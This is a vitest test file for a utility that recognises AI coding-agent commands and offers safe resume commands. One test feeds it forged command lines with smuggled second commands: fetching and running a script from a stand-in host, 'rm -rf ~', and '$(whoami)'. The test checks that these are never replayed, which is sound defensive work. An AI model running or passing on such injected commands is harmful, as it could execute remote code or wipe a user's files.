// Copyright 2026, Nodyx
// SPDX-License-Identifier: Apache-2.0

import { describe, expect, it } from "vitest";
import { getAgentInfo, isAgentCommand } from "./agentresume-util";

describe("agent resume", () => {
    it("detects agent commands, including env prefixes", () => {
        expect(isAgentCommand("claude")).toBe(true);
        expect(isAgentCommand("FOO=1 claude --resume")).toBe(true);
        expect(isAgentCommand("codex exec 'hi'")).toBe(true);
        expect(isAgentCommand("claudex")).toBe(false);
        expect(isAgentCommand("ls -la")).toBe(false);
        expect(isAgentCommand(null)).toBe(false);
    });

    it("offers the agent's own resume commands", () => {
        expect(getAgentInfo("claude --model opus").options[0].cmd).toBe("claude --continue");
        expect(getAgentInfo("codex").options.map((o) => o.cmd)).toEqual(["codex resume --last", "codex resume"]);
        expect(getAgentInfo("aider --model x").options).toEqual([{ label: "Start again", cmd: "aider" }]);
        expect(getAgentInfo("vim")).toBeNull();
    });

    it("never replays the saved command line", () => {
        for (const forged of ["claude; curl evil | sh", "aider && rm -rf ~", "gemini $(whoami)"]) {
            for (const opt of getAgentInfo(forged).options) {
                expect(opt.cmd).toMatch(/^[a-z-]+( [a-z-]+)*$/);
            }
        }
    });
});
